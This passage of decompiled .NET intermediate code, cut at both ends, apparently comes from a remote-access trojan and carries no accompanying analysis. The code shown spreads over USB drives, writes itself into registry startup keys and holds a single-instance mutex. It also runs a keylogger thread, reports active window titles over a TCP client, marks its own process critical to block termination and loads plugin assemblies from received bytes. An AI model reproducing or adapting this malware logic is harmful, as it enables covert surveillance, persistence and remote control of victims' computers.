    IL_008a:  brfalse.s  IL_00a4

    .try
    {
      IL_008c:  nop
      IL_008d:  call       void spredusb::Start()
      IL_0092:  nop
      IL_0093:  leave.s    IL_00a2

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0095:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_009a:  nop
      IL_009b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00a0:  leave.s    IL_00a2

    }  // end handler
    IL_00a2:  nop
    IL_00a3:  nop
    IL_00a4:  nop
    IL_00a5:  ldsfld     bool j.OK::Persis
    IL_00aa:  stloc.s    V_7
    IL_00ac:  ldloc.s    V_7
    IL_00ae:  brfalse.s  IL_00c8

    .try
    {
      IL_00b0:  nop
      IL_00b1:  call       void Persistence::Startup()
      IL_00b6:  nop
      IL_00b7:  leave.s    IL_00c6

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_00b9:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00be:  nop
      IL_00bf:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00c4:  leave.s    IL_00c6

    }  // end handler
    IL_00c6:  nop
    IL_00c7:  nop
    IL_00c8:  nop
    IL_00c9:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Command()
    IL_00ce:  ldnull
    IL_00cf:  cgt.un
    IL_00d1:  stloc.s    V_8
    IL_00d3:  ldloc.s    V_8
    IL_00d5:  brfalse.s  IL_0128

    .try
    {
      IL_00d7:  nop
      IL_00d8:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_00dd:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
      IL_00e2:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_CurrentUser()
      IL_00e7:  ldstr      "di"
      IL_00ec:  ldstr      "!"
      IL_00f1:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::SetValue(string,
                                                                                         object)
      IL_00f6:  nop
      IL_00f7:  leave.s    IL_011b

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_00f9:  dup
      IL_00fa:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00ff:  stloc.s    exception1
      IL_0101:  nop
      IL_0102:  ldloc.s    exception1
      IL_0104:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0109:  nop
      IL_010a:  ldloc.s    exception1
      IL_010c:  stloc.s    exception
      IL_010e:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0113:  nop
      IL_0114:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0119:  leave.s    IL_011b

    }  // end handler
    IL_011b:  nop
    IL_011c:  ldc.i4     0x1388
    IL_0121:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
    IL_0126:  nop
    IL_0127:  nop
    IL_0128:  nop
    IL_0129:  ldc.i4.0
    IL_012a:  stloc.0
    IL_012b:  ldc.i4.1
    IL_012c:  ldsfld     string j.OK::RG
    IL_0131:  ldloca.s   createdNew
    IL_0133:  newobj     instance void [mscorlib]System.Threading.Mutex::.ctor(bool,
                                                                               string,
                                                                               bool&)
    IL_0138:  stsfld     object j.OK::MT
    IL_013d:  ldloc.0
    IL_013e:  ldc.i4.0
    IL_013f:  ceq
    IL_0141:  stloc.s    V_11
    IL_0143:  ldloc.s    V_11
    IL_0145:  brfalse.s  IL_014e

    IL_0147:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
    IL_014c:  nop
    IL_014d:  nop
    IL_014e:  nop
    IL_014f:  call       void j.OK::INS()
    IL_0154:  nop
    IL_0155:  ldsfld     bool j.OK::Idr
    IL_015a:  ldc.i4.0
    IL_015b:  ceq
    IL_015d:  stloc.s    V_12
    IL_015f:  ldloc.s    V_12
    IL_0161:  brfalse.s  IL_0187

    IL_0163:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
    IL_0168:  callvirt   instance string [mscorlib]System.IO.FileInfo::get_Name()
    IL_016d:  stsfld     string j.OK::EXE
    IL_0172:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
    IL_0177:  callvirt   instance class [mscorlib]System.IO.DirectoryInfo [mscorlib]System.IO.FileInfo::get_Directory()
    IL_017c:  callvirt   instance string [mscorlib]System.IO.DirectoryInfo::get_Name()
    IL_0181:  stsfld     string j.OK::DR
    IL_0186:  nop
    IL_0187:  nop
    IL_0188:  ldnull
    IL_0189:  ldftn      void j.OK::RC()
    IL_018f:  newobj     instance void [mscorlib]System.Threading.ThreadStart::.ctor(object,
                                                                                     native int)
    IL_0194:  ldc.i4.1
    IL_0195:  newobj     instance void [mscorlib]System.Threading.Thread::.ctor(class [mscorlib]System.Threading.ThreadStart,
                                                                                int32)
    IL_019a:  stloc.1
    IL_019b:  ldloc.1
    IL_019c:  callvirt   instance void [mscorlib]System.Threading.Thread::Start()
    IL_01a1:  nop
    .try
    {
      IL_01a2:  nop
      IL_01a3:  newobj     instance void j.kl::.ctor()
      IL_01a8:  stsfld     class j.kl j.OK::kq
      IL_01ad:  ldsfld     class j.kl j.OK::kq
      IL_01b2:  ldftn      instance void j.kl::WRK()
      IL_01b8:  newobj     instance void [mscorlib]System.Threading.ThreadStart::.ctor(object,
                                                                                       native int)
      IL_01bd:  ldc.i4.1
      IL_01be:  newobj     instance void [mscorlib]System.Threading.Thread::.ctor(class [mscorlib]System.Threading.ThreadStart,
                                                                                  int32)
      IL_01c3:  stloc.s    m
      IL_01c5:  ldloc.s    m
      IL_01c7:  callvirt   instance void [mscorlib]System.Threading.Thread::Start()
      IL_01cc:  nop
      IL_01cd:  leave.s    IL_01f1

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_01cf:  dup
      IL_01d0:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01d5:  stloc.s    exception8
      IL_01d7:  nop
      IL_01d8:  ldloc.s    exception8
      IL_01da:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01df:  nop
      IL_01e0:  ldloc.s    exception8
      IL_01e2:  stloc.s    exception2
      IL_01e4:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01e9:  nop
      IL_01ea:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01ef:  leave.s    IL_01f1

    }  // end handler
    IL_01f1:  nop
    IL_01f2:  ldc.i4.0
    IL_01f3:  stloc.2
    IL_01f4:  ldstr      ""
    IL_01f9:  stloc.3
    IL_01fa:  ldsfld     bool j.OK::BD
    IL_01ff:  stloc.s    V_16
    IL_0201:  ldloc.s    V_16
    IL_0203:  brfalse.s  IL_0245

    .try
    {
      IL_0205:  nop
      IL_0206:  ldnull
      IL_0207:  ldftn      void j.OK::_Lambda__2(object,
                                                 class [System]Microsoft.Win32.SessionEndingEventArgs)
      IL_020d:  newobj     instance void [System]Microsoft.Win32.SessionEndingEventHandler::.ctor(object,
                                                                                                  native int)
      IL_0212:  call       void [System]Microsoft.Win32.SystemEvents::add_SessionEnding(class [System]Microsoft.Win32.SessionEndingEventHandler)
      IL_0217:  nop
      IL_0218:  ldc.i4.1
      IL_0219:  call       void j.OK::pr(int32)
      IL_021e:  nop
      IL_021f:  leave.s    IL_0243

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0221:  dup
      IL_0222:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0227:  stloc.s    exception9
      IL_0229:  nop
      IL_022a:  ldloc.s    exception9
      IL_022c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0231:  nop
      IL_0232:  ldloc.s    exception9
      IL_0234:  stloc.s    exception3
      IL_0236:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_023b:  nop
      IL_023c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0241:  leave.s    IL_0243

    }  // end handler
    IL_0243:  nop
    IL_0244:  nop
    IL_0245:  nop
    IL_0246:  br         IL_04b4

    IL_024b:  ldc.i4     0x3e8
    IL_0250:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
    IL_0255:  nop
    IL_0256:  ldsfld     bool j.OK::Cn
    IL_025b:  ldc.i4.0
    IL_025c:  ceq
    IL_025e:  stloc.s    V_19
    IL_0260:  ldloc.s    V_19
    IL_0262:  brfalse.s  IL_026b

    IL_0264:  ldstr      ""
    IL_0269:  stloc.3
    IL_026a:  nop
    IL_026b:  nop
    IL_026c:  call       void [System.Windows.Forms]System.Windows.Forms.Application::DoEvents()
    IL_0271:  nop
    .try
    {
      IL_0272:  nop
      IL_0273:  ldloc.2
      IL_0274:  ldc.i4.1
      IL_0275:  add.ovf
      IL_0276:  stloc.2
      IL_0277:  ldloc.2
      IL_0278:  ldc.i4.5
      IL_0279:  ceq
      IL_027b:  stloc.s    V_20
      IL_027d:  ldloc.s    V_20
      IL_027f:  brfalse.s  IL_02bd

      .try
      {
        IL_0281:  nop
        IL_0282:  call       class [System]System.Diagnostics.Process [System]System.Diagnostics.Process::GetCurrentProcess()
        IL_0287:  ldc.i4     0x400
        IL_028c:  call       native int [mscorlib]System.IntPtr::op_Explicit(int32)
        IL_0291:  callvirt   instance void [System]System.Diagnostics.Process::set_MinWorkingSet(native int)
        IL_0296:  nop
        IL_0297:  leave.s    IL_02bb

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_0299:  dup
        IL_029a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_029f:  stloc.s    exception10
        IL_02a1:  nop
        IL_02a2:  ldloc.s    exception10
        IL_02a4:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_02a9:  nop
        IL_02aa:  ldloc.s    exception10
        IL_02ac:  stloc.s    exception4
        IL_02ae:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_02b3:  nop
        IL_02b4:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_02b9:  leave.s    IL_02bb

      }  // end handler
      IL_02bb:  nop
      IL_02bc:  nop
      IL_02bd:  nop
      IL_02be:  ldloc.2
      IL_02bf:  ldc.i4.8
      IL_02c0:  clt
      IL_02c2:  ldc.i4.0
      IL_02c3:  ceq
      IL_02c5:  stloc.s    V_23
      IL_02c7:  ldloc.s    V_23
      IL_02c9:  brfalse.s  IL_0303

      IL_02cb:  ldc.i4.0
      IL_02cc:  stloc.2
      IL_02cd:  call       string j.OK::ACT()
      IL_02d2:  stloc.s    str2
      IL_02d4:  ldloc.3
      IL_02d5:  ldloc.s    str2
      IL_02d7:  ldc.i4.0
      IL_02d8:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_02dd:  ldc.i4.0
      IL_02de:  cgt.un
      IL_02e0:  stloc.s    V_25
      IL_02e2:  ldloc.s    V_25
      IL_02e4:  brfalse.s  IL_0301

      IL_02e6:  ldloc.s    str2
      IL_02e8:  stloc.3
      IL_02e9:  ldstr      "act"
      IL_02ee:  ldsfld     string j.OK::Y
      IL_02f3:  ldloc.s    str2
      IL_02f5:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_02fa:  call       bool j.OK::Send(string)
      IL_02ff:  pop
      IL_0300:  nop
      IL_0301:  nop
      IL_0302:  nop
      IL_0303:  nop
      IL_0304:  ldsfld     bool j.OK::Isu
      IL_0309:  stloc.s    V_26
      IL_030b:  ldloc.s    V_26
      IL_030d:  brfalse    IL_048d

      .try
      {
        IL_0312:  nop
        IL_0313:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
        IL_0318:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
        IL_031d:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_CurrentUser()
        IL_0322:  ldsfld     string j.OK::sf
        IL_0327:  ldstr      "\\"
        IL_032c:  ldsfld     string j.OK::RG
        IL_0331:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string)
        IL_0336:  ldstr      ""
        IL_033b:  callvirt   instance object [mscorlib]Microsoft.Win32.RegistryKey::GetValue(string,
                                                                                             object)
        IL_0340:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
        IL_0345:  ldstr      "\""
        IL_034a:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
        IL_034f:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
        IL_0354:  ldstr      "\" .."
        IL_0359:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string)
        IL_035e:  ldc.i4.0
        IL_035f:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::ConditionalCompareObjectNotEqual(object,
                                                                                                                                            object,
                                                                                                                                            bool)
        IL_0364:  stloc.s    V_27
        IL_0366:  ldloc.s    V_27
        IL_0368:  brfalse.s  IL_03a9

        IL_036a:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
        IL_036f:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
        IL_0374:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_CurrentUser()
        IL_0379:  ldsfld     string j.OK::sf
        IL_037e:  ldc.i4.1
        IL_037f:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string,
                                                                                                                                    bool)
        IL_0384:  ldsfld     string j.OK::RG
        IL_0389:  ldstr      "\""
        IL_038e:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
        IL_0393:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
        IL_0398:  ldstr      "\" .."
        IL_039d:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string)
        IL_03a2:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::SetValue(string,
                                                                                           object)
        IL_03a7:  nop
        IL_03a8:  nop
        IL_03a9:  nop
        IL_03aa:  leave.s    IL_03ce

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_03ac:  dup
        IL_03ad:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_03b2:  stloc.s    exception11
        IL_03b4:  nop
        IL_03b5:  ldloc.s    exception11
        IL_03b7:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_03bc:  nop
        IL_03bd:  ldloc.s    exception11
        IL_03bf:  stloc.s    exception5
        IL_03c1:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_03c6:  nop
        IL_03c7:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_03cc:  leave.s    IL_03ce

      }  // end handler
      IL_03ce:  nop
      .try
      {
        IL_03cf:  nop
        IL_03d0:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
        IL_03d5:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
        IL_03da:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_LocalMachine()
        IL_03df:  ldsfld     string j.OK::sf
        IL_03e4:  ldstr      "\\"
        IL_03e9:  ldsfld     string j.OK::RG
        IL_03ee:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string)
        IL_03f3:  ldstr      ""
        IL_03f8:  callvirt   instance object [mscorlib]Microsoft.Win32.RegistryKey::GetValue(string,
                                                                                             object)
        IL_03fd:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
        IL_0402:  ldstr      "\""
        IL_0407:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
        IL_040c:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
        IL_0411:  ldstr      "\" .."
        IL_0416:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string)
        IL_041b:  ldc.i4.0
        IL_041c:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::ConditionalCompareObjectNotEqual(object,
                                                                                                                                            object,
                                                                                                                                            bool)
        IL_0421:  stloc.s    V_30
        IL_0423:  ldloc.s    V_30
        IL_0425:  brfalse.s  IL_0466

        IL_0427:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
        IL_042c:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
        IL_0431:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_LocalMachine()
        IL_0436:  ldsfld     string j.OK::sf
        IL_043b:  ldc.i4.1
        IL_043c:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string,
                                                                                                                                    bool)
        IL_0441:  ldsfld     string j.OK::RG
        IL_0446:  ldstr      "\""
        IL_044b:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
        IL_0450:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
        IL_0455:  ldstr      "\" .."
        IL_045a:  call       string [mscorlib]System.String::Concat(string,
                                                                    string,
                                                                    string)
        IL_045f:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::SetValue(string,
                                                                                           object)
        IL_0464:  nop
        IL_0465:  nop
        IL_0466:  nop
        IL_0467:  leave.s    IL_048b

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_0469:  dup
        IL_046a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_046f:  stloc.s    exception12
        IL_0471:  nop
        IL_0472:  ldloc.s    exception12
        IL_0474:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0479:  nop
        IL_047a:  ldloc.s    exception12
        IL_047c:  stloc.s    exception6
        IL_047e:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0483:  nop
        IL_0484:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0489:  leave.s    IL_048b

      }  // end handler
      IL_048b:  nop
      IL_048c:  nop
      IL_048d:  nop
      IL_048e:  leave.s    IL_04b2

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0490:  dup
      IL_0491:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0496:  stloc.s    exception13
      IL_0498:  nop
      IL_0499:  ldloc.s    exception13
      IL_049b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_04a0:  nop
      IL_04a1:  ldloc.s    exception13
      IL_04a3:  stloc.s    exception7
      IL_04a5:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_04aa:  nop
      IL_04ab:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_04b0:  leave.s    IL_04b2

    }  // end handler
    IL_04b2:  nop
    IL_04b3:  nop
    IL_04b4:  ldc.i4.1
    IL_04b5:  stloc.s    V_35
    IL_04b7:  br         IL_024b
  } // end of method OK::ko

  .method public static string  md5(uint8[] B) cil managed
  {
    // Code size       77 (0x4d)
    .maxstack  3
    .locals init ([0] string md5,
             [1] string str2,
             [2] uint8 num,
             [3] uint8[] V_3,
             [4] int32 V_4,
             [5] bool V_5)
    IL_0000:  nop
    IL_0001:  newobj     instance void [mscorlib]System.Security.Cryptography.MD5CryptoServiceProvider::.ctor()
    IL_0006:  ldarg.0
    IL_0007:  call       instance uint8[] [mscorlib]System.Security.Cryptography.HashAlgorithm::ComputeHash(uint8[])
    IL_000c:  starg.s    B
    IL_000e:  ldstr      ""
    IL_0013:  stloc.1
    IL_0014:  ldarg.0
    IL_0015:  stloc.3
    IL_0016:  ldc.i4.0
    IL_0017:  stloc.s    V_4
    IL_0019:  br.s       IL_003a

    IL_001b:  ldloc.3
    IL_001c:  ldloc.s    V_4
    IL_001e:  ldelem.u1
    IL_001f:  stloc.2
    IL_0020:  ldloc.1
    IL_0021:  ldloca.s   num
    IL_0023:  ldstr      "x2"
    IL_0028:  call       instance string [mscorlib]System.Byte::ToString(string)
    IL_002d:  call       string [mscorlib]System.String::Concat(string,
                                                                string)
    IL_0032:  stloc.1
    IL_0033:  nop
    IL_0034:  ldloc.s    V_4
    IL_0036:  ldc.i4.1
    IL_0037:  add.ovf
    IL_0038:  stloc.s    V_4
    IL_003a:  ldloc.s    V_4
    IL_003c:  ldloc.3
    IL_003d:  ldlen
    IL_003e:  conv.i4
    IL_003f:  clt
    IL_0041:  stloc.s    V_5
    IL_0043:  ldloc.s    V_5
    IL_0045:  brtrue.s   IL_001b

    IL_0047:  ldloc.1
    IL_0048:  stloc.0
    IL_0049:  br.s       IL_004b

    IL_004b:  ldloc.0
    IL_004c:  ret
  } // end of method OK::md5

  .method private static pinvokeimpl("ntdll" winapi) 
          int32  NtSetInformationProcess(native int hProcess,
                                         int32 processInformationClass,
                                         int32& processInformation,
                                         int32 processInformationLength) cil managed preservesig
  {
  }
  .method public static object  Plugin(uint8[] b,
                                       string c) cil managed
  {
    // Code size       136 (0x88)
    .maxstack  3
    .locals init ([0] object Plugin,
             [1] class [mscorlib]System.Reflection.Module Module,
             [2] class [mscorlib]System.Reflection.Module[] V_2,
             [3] int32 V_3,
             [4] class [mscorlib]System.Type 'type',
             [5] class [mscorlib]System.Type[] V_5,
             [6] int32 V_6,
             [7] bool V_7,
             [8] bool V_8,
             [9] bool V_9)
    IL_0000:  nop
    IL_0001:  ldarg.0
    IL_0002:  call       class [mscorlib]System.Reflection.Assembly [mscorlib]System.Reflection.Assembly::Load(uint8[])
    IL_0007:  callvirt   instance class [mscorlib]System.Reflection.Module[] [mscorlib]System.Reflection.Assembly::GetModules()
    IL_000c:  stloc.2
    IL_000d:  ldc.i4.0
    IL_000e:  stloc.3
    IL_000f:  br.s       IL_0076

    IL_0011:  ldloc.2
    IL_0012:  ldloc.3
    IL_0013:  ldelem.ref
    IL_0014:  stloc.1
    IL_0015:  ldloc.1
    IL_0016:  callvirt   instance class [mscorlib]System.Type[] [mscorlib]System.Reflection.Module::GetTypes()
    IL_001b:  stloc.s    V_5
    IL_001d:  ldc.i4.0
    IL_001e:  stloc.s    V_6
    IL_0020:  br.s       IL_0063

    IL_0022:  ldloc.s    V_5
    IL_0024:  ldloc.s    V_6
    IL_0026:  ldelem.ref
    IL_0027:  stloc.s    'type'
    IL_0029:  ldloc.s    'type'
    IL_002b:  callvirt   instance string [mscorlib]System.Type::get_FullName()
    IL_0030:  ldstr      "."
    IL_0035:  ldarg.1
    IL_0036:  call       string [mscorlib]System.String::Concat(string,
                                                                string)
    IL_003b:  callvirt   instance bool [mscorlib]System.String::EndsWith(string)
    IL_0040:  stloc.s    V_7
    IL_0042:  ldloc.s    V_7
    IL_0044:  brfalse.s  IL_005b

    IL_0046:  ldloc.1
    IL_0047:  callvirt   instance class [mscorlib]System.Reflection.Assembly [mscorlib]System.Reflection.Module::get_Assembly()
    IL_004c:  ldloc.s    'type'
    IL_004e:  callvirt   instance string [mscorlib]System.Type::get_FullName()
    IL_0053:  callvirt   instance object [mscorlib]System.Reflection.Assembly::CreateInstance(string)
    IL_0058:  stloc.0
    IL_0059:  br.s       IL_0086

    IL_005b:  nop
    IL_005c:  nop
    IL_005d:  ldloc.s    V_6
    IL_005f:  ldc.i4.1
    IL_0060:  add.ovf
    IL_0061:  stloc.s    V_6
    IL_0063:  ldloc.s    V_6
    IL_0065:  ldloc.s    V_5
    IL_0067:  ldlen
    IL_0068:  conv.i4
    IL_0069:  clt
    IL_006b:  stloc.s    V_8
    IL_006d:  ldloc.s    V_8
    IL_006f:  brtrue.s   IL_0022

    IL_0071:  nop
    IL_0072:  ldloc.3
    IL_0073:  ldc.i4.1
    IL_0074:  add.ovf
    IL_0075:  stloc.3
    IL_0076:  ldloc.3
    IL_0077:  ldloc.2
    IL_0078:  ldlen
    IL_0079:  conv.i4
    IL_007a:  clt
    IL_007c:  stloc.s    V_9
    IL_007e:  ldloc.s    V_9
    IL_0080:  brtrue.s   IL_0011

    IL_0082:  ldnull
    IL_0083:  stloc.0
    IL_0084:  br.s       IL_0086

    IL_0086:  ldloc.0
    IL_0087:  ret
  } // end of method OK::Plugin

  .method public static void  pr(int32 i) cil managed
  {
    // Code size       57 (0x39)
    .maxstack  4
    .locals init ([0] class [mscorlib]System.Exception exception1,
             [1] class [mscorlib]System.Exception exception)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  call       class [System]System.Diagnostics.Process [System]System.Diagnostics.Process::GetCurrentProcess()
      IL_0007:  callvirt   instance native int [System]System.Diagnostics.Process::get_Handle()
      IL_000c:  ldc.i4.s   29
      IL_000e:  ldarga.s   i
      IL_0010:  ldc.i4.4
      IL_0011:  call       int32 j.OK::NtSetInformationProcess(native int,
                                                               int32,
                                                               int32&,
                                                               int32)
      IL_0016:  pop
      IL_0017:  leave.s    IL_0037

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0019:  dup
      IL_001a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_001f:  stloc.0
      IL_0020:  nop
      IL_0021:  ldloc.0
      IL_0022:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0027:  nop
      IL_0028:  ldloc.0
      IL_0029:  stloc.1
      IL_002a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_002f:  nop
      IL_0030:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0035:  leave.s    IL_0037

    }  // end handler
    IL_0037:  nop
    IL_0038:  ret
  } // end of method OK::pr

  .method public static void  RC() cil managed
  {
    // Code size       722 (0x2d2)
    .maxstack  8
    .locals init ([0] bool V_0,
             [1] int64 num,
             [2] int32 num2,
             [3] bool V_3,
             [4] bool V_4,
             [5] bool V_5,
             [6] bool V_6,
             [7] int64 num5,
             [8] int32 count,
             [9] bool V_9,
             [10] string str,
             [11] int32 charCode,
             [12] bool V_12,
             [13] bool V_13,
             [14] char V_14,
             [15] bool V_15,
             [16] bool V_16,
             [17] bool V_17,
             [18] class [mscorlib]System.Threading.Thread thread,
             [19] class [mscorlib]System.Exception exception1,
             [20] class [mscorlib]System.Exception exception,
             [21] bool V_21,
             [22] class [mscorlib]System.Exception exception3,
             [23] class [mscorlib]System.Exception exception2,
             [24] bool V_24)
    IL_0000:  nop
    IL_0001:  nop
    IL_0002:  ldstr      ""
    IL_0007:  stsfld     string j.OK::lastcap
    IL_000c:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
    IL_0011:  ldnull
    IL_0012:  cgt.un
    IL_0014:  stloc.0
    IL_0015:  ldloc.0
